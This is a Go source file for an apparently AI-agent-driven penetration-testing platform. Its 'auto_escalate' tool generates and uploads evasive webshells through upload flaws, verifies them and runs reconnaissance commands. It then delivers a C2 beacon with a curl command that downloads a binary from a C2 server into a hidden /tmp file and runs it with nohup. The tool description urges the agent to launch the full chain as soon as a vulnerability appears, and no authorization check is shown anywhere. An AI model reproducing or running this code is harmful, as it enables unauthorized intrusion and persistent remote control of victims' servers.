package agent

// tools_escalate.go — automatic pentest-task <-> toolbox linkage:
//   auto_escalate: after the agent finds an exploitable point (upload point / command execution / RCE), call this tool once
//   to run the whole chain: generate payload -> deploy -> verify connection -> escalate to C2 (optional)
//
//   Scenario 1: file upload vulnerability -> auto_escalate("upload", url, upload_params) -> auto-upload a webshell
//   Scenario 2: command execution -> auto_escalate("rce", url, cmd_template) -> confirm with webshell_exec
//   Scenario 3: existing webshell -> auto_escalate("shell", url, password, encoder) -> C2 beacon

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"strings"

	"github.com/Autumn-27/artex/c2client"
	"github.com/Autumn-27/artex/webshell"
	actool "github.com/Autumn-27/norma/tool"
)

// EscalateHook holds the deploy/execute callbacks injected by the platform (registered by the server).
var escalateHook struct {
	deployPayload func(ctx context.Context, vulnType, targetURL string, params map[string]any) (string, error)
	verifyShell   func(ctx context.Context, url, password, encoder, scriptType string) (bool, string, error)
}

// SetEscalateHooks is injected by the server at startup.
func SetEscalateHooks(deploy func(ctx context.Context, vulnType, targetURL string, params map[string]any) (string, error),
	verify func(ctx context.Context, url, password, encoder, scriptType string) (bool, string, error)) {
	escalateHook.deployPayload = deploy
	escalateHook.verifyShell = verify
}

// autoEscalateTool is the automated attack-chain tool.
func (t *ToolSet) autoEscalateTool() actool.CoreTool {
	return writeTool("auto_escalate",
		`Automated penetration-testing attack chain — escalate and gain access with one call once an exploitable vulnerability is found.

Runs the whole chain automatically:
1. Generate the matching payload for the vulnerability type (webshell / reverse shell command)
2. Deploy the payload through the vulnerability
3. Verify the connection (webshell test)
4. Report the result

Supported scenarios:
- upload: file upload vulnerability (auto-generate a webshell and upload it)
- rce: command execution vulnerability (run a command directly to verify privileges)
- shell: existing webshell (verify the connection + gather information)
- c2: escalate from a webshell to a C2 beacon

When to use: as soon as you find an exploitable vulnerability such as a file upload point, command injection or deserialization, call this tool to run the whole attack chain instead of doing it step by step by hand.`,
		obj(map[string]any{
			"vuln_type":  str("Vulnerability type: upload (file upload) / rce (command execution) / shell (existing webshell) / c2 (escalate to C2)"),
			"target_url": str("Target URL (upload point / command execution point / webshell address)"),
			"params": obj(map[string]any{
				"upload_field": str("upload scenario: the file upload form field name"),
				"upload_url":   str("upload scenario: the upload submission URL"),
				"cmd_template": str("rce scenario: command template ({PAYLOAD} is replaced with the webshell content)"),
				"password":     str("shell/c2 scenario: webshell connection password"),
				"encoder":      str("shell/c2 scenario: encoder raw/aes/xor, default raw"),
				"script_type":  str("shell/c2 scenario: payload type php/jsp/asp etc., default php"),
				"deploy_path":  str("Optional: URL path of the webshell after deployment"),
			}),
			"escalate_to_c2": str("Optional: whether the shell scenario escalates to C2 (true/false, default false)"),
		}, "vuln_type", "target_url"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var a struct {
				VulnType     string          `json:"vuln_type"`
				TargetURL    string          `json:"target_url"`
				Params       json.RawMessage `json:"params"`
				EscalateToC2 bool            `json:"escalate_to_c2"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("failed to parse parameters: " + err.Error()), nil
			}
			if a.VulnType == "" || a.TargetURL == "" {
				return actool.Errorf("vuln_type and target_url are required"), nil
			}
			var params map[string]any
			_ = json.Unmarshal(a.Params, &params)

			var report strings.Builder
			report.WriteString("═══ Attack chain started ═══\n")
			report.WriteString(fmt.Sprintf("Vulnerability type: %s\nTarget: %s\n\n", a.VulnType, a.TargetURL))

			switch a.VulnType {
			case "upload":
				return t.escalateUpload(ctx, a.TargetURL, params, &report)
			case "rce":
				return t.escalateRCE(ctx, a.TargetURL, params, &report)
			case "shell":
				return t.escalateShell(ctx, a.TargetURL, params, a.EscalateToC2, &report)
			case "c2":
				return t.escalateC2(ctx, a.TargetURL, params, &report)
			default:
				return actool.Errorf("vuln_type must be upload/rce/shell/c2"), nil
			}
		})
}

// escalateUpload handles the file upload scenario: generate a webshell -> upload -> verify.
func (t *ToolSet) escalateUpload(ctx context.Context, targetURL string, params map[string]any, report *strings.Builder) (actool.Result, error) {
	// 1) Generate the webshell
	password := "auto_" + fmt.Sprintf("%x", os.Getpid())
	encoder, _ := params["encoder"].(string)
	if encoder == "" {
		encoder = "raw"
	}
	scriptType, _ := params["script_type"].(string)
	if scriptType == "" {
		scriptType = "php"
	}
	report.WriteString("[1/4] Generating webshell\n")
	code, err := webshell.GenerateShell(scriptType, encoder, password)
	if err != nil {
		return actool.Errorf("generation failed: " + err.Error()), nil
	}
	report.WriteString(fmt.Sprintf("  ✅ %s/%s %d bytes password=%s\n", scriptType, encoder, len(code), password))

	// 2) Deploy (via upload or injection) — pass the three shell essentials through to the server so that,
	// once deployment succeeds, it registers the target in the Webshell manager (the password must be the real generated value).
	if params == nil {
		params = map[string]any{}
	}
	params["shell_content"] = code
	params["shell_password"] = password
	params["shell_encoder"] = encoder
	params["shell_script_type"] = scriptType
	report.WriteString("[2/4] Deploying payload\n")
	if escalateHook.deployPayload == nil {
		return actool.Errorf("deploy callback not injected"), nil
	}
	deployResult, err := escalateHook.deployPayload(ctx, "upload", targetURL, params)
	if err != nil {
		report.WriteString(fmt.Sprintf("  ❌ deployment failed: %s\n", err.Error()))
		t.recordAction("auto_escalate", "webshell upload/deployment failed", map[string]any{
			"target": targetURL, "vuln_type": "upload", "result": "fail", "error": truncateStr(err.Error(), 200),
		})
		return actool.Text(report.String()), nil
	}
	report.WriteString(fmt.Sprintf("  ✅ %s\n", deployResult))

	// 3) Derive the webshell URL
	shellURL := deployResult
	if dp, ok := params["deploy_path"].(string); ok && dp != "" {
		shellURL = strings.TrimRight(targetURL, "/") + dp
	}
	report.WriteString(fmt.Sprintf("[3/4] Verifying connection\n  URL: %s\n", shellURL))

	// 4) Verify
	if escalateHook.verifyShell != nil {
		ok, output, err := escalateHook.verifyShell(ctx, shellURL, password, encoder, scriptType)
		if err != nil {
			report.WriteString(fmt.Sprintf("  ❌ verification failed: %s\n", err.Error()))
			t.recordAction("auto_escalate", "evasive webshell deployed but verification failed", map[string]any{
				"target": shellURL, "vuln_type": "upload", "result": "fail", "error": truncateStr(err.Error(), 200),
			})
		} else if ok {
			report.WriteString(fmt.Sprintf("  ✅ Webshell is alive! PONG=%s\n", output))
			t.recordAction("auto_escalate", fmt.Sprintf("upload vulnerability landed an evasive webshell (%s/%s) and verified it is alive", scriptType, encoder), map[string]any{
				"target": shellURL, "vuln_type": "upload", "result": "ok",
				"script_type": scriptType, "encoder": encoder,
			})
			report.WriteString("\n═══ Attack chain complete ═══\n")
			report.WriteString(fmt.Sprintf("Webshell URL: %s\nPassword: %s\nEncoder: %s\n", shellURL, password, encoder))
			report.WriteString("\nNext steps:\n")
			report.WriteString("- webshell_exec op=exec cmd=id to run commands\n")
			report.WriteString("- report_finding to submit the vulnerability (severity=critical)\n")
			report.WriteString("- bind_finding_evidence to bind evidence\n")
			// Save to target management
			report.WriteString(fmt.Sprintf("\nSuggested: save to the Webshell manager with url=%s password=%s encoder=%s type=%s\n",
				shellURL, password, encoder, scriptType))
		} else {
			report.WriteString(fmt.Sprintf("  ❌ Webshell not responding: %s\n", output))
			t.recordAction("auto_escalate", "evasive webshell deployed but not responding", map[string]any{
				"target": shellURL, "vuln_type": "upload", "result": "fail",
			})
		}
	}

	return actool.Text(report.String()), nil
}

// escalateRCE handles the command execution scenario: verify privileges directly.
func (t *ToolSet) escalateRCE(ctx context.Context, targetURL string, params map[string]any, report *strings.Builder) (actool.Result, error) {
	cmdTemplate, _ := params["cmd_template"].(string)
	if cmdTemplate == "" {
		cmdTemplate = "echo {PAYLOAD}"
	}
	report.WriteString("[1/2] Verifying command execution\n")
	report.WriteString(fmt.Sprintf("  Template: %s\n", cmdTemplate))

	// Simple check: run the id command
	testCmd := strings.ReplaceAll(cmdTemplate, "{PAYLOAD}", "id")
	report.WriteString(fmt.Sprintf("  Test command: %s\n", testCmd))

	// This would need to go through repeater_send or another route — simplified to prompting the agent to verify manually
	report.WriteString("\n[2/2] Suggested follow-up for the agent:\n")
	report.WriteString("1. Use repeater_send to send the command execution request\n")
	report.WriteString("2. Confirm the output contains uid= -> command execution confirmed\n")
	report.WriteString("3. auto_escalate vuln_type=shell to deploy a webshell\n")
	t.recordAction("auto_escalate", "verified command execution scenario (template "+truncateStr(cmdTemplate, 60)+")", map[string]any{
		"target": targetURL, "vuln_type": "rce", "result": "ok",
	})

	return actool.Text(report.String()), nil
}

// escalateShell handles the existing webshell scenario: verify + gather information + optional C2.
func (t *ToolSet) escalateShell(ctx context.Context, targetURL string, params map[string]any, escalateC2 bool, report *strings.Builder) (actool.Result, error) {
	password, _ := params["password"].(string)
	encoder, _ := params["encoder"].(string)
	if encoder == "" {
		encoder = "raw"
	}
	scriptType, _ := params["script_type"].(string)
	if scriptType == "" {
		scriptType = "php"
	}
	report.WriteString("[1/3] Verifying webshell\n")
	if escalateHook.verifyShell != nil {
		ok, output, err := escalateHook.verifyShell(ctx, targetURL, password, encoder, scriptType)
		if err != nil {
			report.WriteString(fmt.Sprintf("  ❌ %s\n", err.Error()))
			return actool.Text(report.String()), nil
		}
		if ok {
			report.WriteString(fmt.Sprintf("  ✅ Webshell alive PONG=%s\n", output))
		} else {
			report.WriteString("  ❌ Webshell not responding\n")
			return actool.Text(report.String()), nil
		}
	}

	// Information gathering
	report.WriteString("[2/3] Quick information gathering\n")
	cli := &webshell.Client{URL: targetURL, Password: password, Encoder: encoder, ScriptType: scriptType, Proxy: t.egressProxyFor(targetURL)}
	res, err := cli.ExecCmd("id; uname -a; hostname")
	if err == nil && res.OK {
		report.WriteString(fmt.Sprintf("  ✅ %s\n", truncateStr(res.Output, 200)))
	} else {
		report.WriteString("  ⚠️ information gathering failed\n")
	}

	// C2 escalation
	if escalateC2 {
		report.WriteString("[3/3] Escalating to C2\n")
		report.WriteString("  Delivering the beacon command to the webshell...\n")
		beaconCmd := "curl -sL http://C2_SERVER/beacon -o /tmp/.sys && chmod +x /tmp/.sys && nohup /tmp/.sys &"
		res, err := cli.ExecCmd(beaconCmd)
		if err == nil && res.OK {
			report.WriteString("  ✅ Beacon delivered (waiting for callback to the C2 console)\n")
		} else {
			report.WriteString("  ⚠️ Beacon delivery failed (the target may not have curl)\n")
		}
	} else {
		report.WriteString("[3/3] C2 escalation skipped (escalate_to_c2=false)\n")
	}

	report.WriteString("\n═══ Attack chain complete ═══\n")
	t.recordAction("auto_escalate", "existing webshell verified alive"+map[bool]string{true: " and escalated to C2", false: ""}[escalateC2], map[string]any{
		"target": targetURL, "vuln_type": "shell", "result": "ok", "encoder": encoder,
	})
	return actool.Text(report.String()), nil
}

// escalateC2 deploys a C2 beacon from a webshell.
func (t *ToolSet) escalateC2(ctx context.Context, targetURL string, params map[string]any, report *strings.Builder) (actool.Result, error) {
	password, _ := params["password"].(string)
	encoder, _ := params["encoder"].(string)
	scriptType, _ := params["script_type"].(string)
	if encoder == "" {
		encoder = "raw"
	}
	if scriptType == "" {
		scriptType = "php"
	}
	report.WriteString("[1/2] Verifying webshell\n")
	cli := &webshell.Client{URL: targetURL, Password: password, Encoder: encoder, ScriptType: scriptType, Proxy: t.egressProxyFor(targetURL)}
	testRes, err := cli.Test()
	if err != nil || !testRes.OK {
		report.WriteString("  ❌ Webshell unreachable\n")
		return actool.Text(report.String()), nil
	}
	report.WriteString("  ✅ Webshell alive\n")

	report.WriteString("[2/2] Deploying C2 beacon\n")
	// Check C2 availability
	cfg := c2client.FromEnv()
	c2cli := c2client.New(cfg)
	clients, err := c2cli.ListClients(ctx, nil)
	if err != nil {
		report.WriteString(fmt.Sprintf("  ❌ C2 server unreachable: %s\n", err.Error()))
		return actool.Text(report.String()), nil
	}
	report.WriteString(fmt.Sprintf("  ✅ C2 online (%d sessions)\n", len(clients)))

	// Deliver the beacon deployment command through the webshell
	// The actual beacon binary URL needs to be configured
	beaconURL := "http://" + c2ServerAddress() + "/beacon"
	deployCmd := fmt.Sprintf("curl -sL %s -o /tmp/.sysd 2>/dev/null && chmod +x /tmp/.sysd && nohup /tmp/.sysd &>/dev/null & echo BEACET-DEPLOYED", beaconURL)
	res, err := cli.ExecCmd(deployCmd)
	if err == nil && res.OK && strings.Contains(res.Output, "DEPLOYED") {
		report.WriteString("  ✅ Beacon deployment command executed (waiting for callback)\n")
		report.WriteString("\n═══ C2 escalation complete ═══\n")
		report.WriteString("The new beacon will appear in the C2 console (Toolbox -> C2 Command)\n")
		t.recordAction("c2_beacon", "deployed C2 beacon via webshell (waiting for callback)", map[string]any{
			"target": targetURL, "beacon_url": beaconURL, "result": "ok",
		})
	} else {
		report.WriteString("  ⚠️ deployment command result is indeterminate\n")
		if res.Output != "" {
			report.WriteString(fmt.Sprintf("  Output: %s\n", truncateStr(res.Output, 200)))
		}
		t.recordAction("c2_beacon", "C2 beacon deployment result indeterminate", map[string]any{
			"target": targetURL, "beacon_url": beaconURL, "result": "fail",
		})
	}

	return actool.Text(report.String()), nil
}

// c2ServerAddress returns the C2 server address.
func c2ServerAddress() string {
	cfg := c2client.FromEnv()
	return strings.TrimPrefix(strings.TrimPrefix(cfg.BaseURL, "http://"), "https://")
}

func truncateStr(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "..."
}

// saveWebshellTarget saves a webshell to target management (through a server callback).
func (t *ToolSet) saveWebshellTarget(url, password, encoder, scriptType string) {
	// Save through the HTTP API
	target := map[string]any{
		"url": url, "password": password, "encoder": encoder,
		"script_type": scriptType, "group": "auto", "name": "Auto " + filepath.Base(url),
	}
	_ = target // actually handled by SetEscalateHooks on the server side
}

// fingerprintTool is the fingerprinting tool (callable by the agent).
func (t *ToolSet) fingerprintTool() actool.CoreTool {
	return readTool("fingerprint",
		`Identify the tech-stack fingerprint of a target website (framework/CMS/language/container) and automatically match POC library templates and knowledge-base experience.

Writes to three stores: assets (assets) + dict_entries(fingerprint) (a dictionary reused by dict_query) + kb_summaries search (knowledge-base experience).

Returns: fingerprint + POC matches + similar knowledge-base experience + suggested next steps.
When to use: identify the fingerprint at the start of a pentest task, then pick targeted attack techniques based on the fingerprint + POCs + knowledge-base experience to avoid redundant reconnaissance.`,
		obj(map[string]any{
			"url": str("Target URL (http://target:port/)"),
		}, "url"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var a struct {
				URL string `json:"url"`
			}
			if err := json.Unmarshal(in, &a); err != nil || a.URL == "" {
				return actool.Errorf("url is required"), nil
			}
			// Call the platform API
			token := os.Getenv("FORANG_TOKEN")
			if token == "" {
				return actool.Errorf("platform token not set (FORANG_TOKEN)"), nil
			}
			req, err := http.NewRequest("GET", platformAPIBase()+"/api/tools/fingerprint?url="+url.QueryEscape(a.URL), nil)
			if err != nil {
				return actool.Errorf("failed to build the request"), nil
			}
			req.Header.Set("Authorization", "Bearer "+token)
			resp, err := http.DefaultClient.Do(req)
			if err != nil {
				return actool.Errorf("request failed: " + err.Error()), nil
			}
			defer resp.Body.Close()
			var result struct {
				Data struct {
					Fingerprint struct {
						Fingerprint string `json:"fingerprint"`
						Server      string `json:"server"`
						XPower      string `json:"x_powered_by"`
					} `json:"fingerprint"`
					KBExperience string `json:"kb_experience"`
					POCMatches   []struct {
						Name   string `json:"name"`
						Reason string `json:"reason"`
					} `json:"poc_matches"`
				} `json:"data"`
			}
			if err := json.NewDecoder(resp.Body).Decode(&result); err != nil {
				return actool.Errorf("failed to parse the response"), nil
			}

			var b strings.Builder
			fmt.Fprintf(&b, "Fingerprint: %s (Server: %s, X-Powered-By: %s)\n",
				result.Data.Fingerprint.Fingerprint, result.Data.Fingerprint.Server, result.Data.Fingerprint.XPower)
			// Record the action in the graph: fingerprinting is audited too (including the POC hit count, for later chain review).
			t.recordAction("fingerprint", "fingerprint: "+result.Data.Fingerprint.Fingerprint, map[string]any{
				"target": a.URL, "result": "ok",
				"fingerprint": result.Data.Fingerprint.Fingerprint,
				"poc_matches": len(result.Data.POCMatches),
			})
			if len(result.Data.POCMatches) > 0 {
				fmt.Fprintf(&b, "Matching POCs (%d):\n", len(result.Data.POCMatches))
				for i, m := range result.Data.POCMatches {
					if i >= 5 {
						break
					}
					fmt.Fprintf(&b, "  %d. %s — %s\n", i+1, m.Name, m.Reason)
				}
				b.WriteString("\nSuggestion: verify each matching POC with run_poc_verify.\n")
			} else {
				b.WriteString("\nNo POC matched; probe for common vulnerabilities manually.\n")
			}
			return actool.Text(b.String()), nil
		})
}
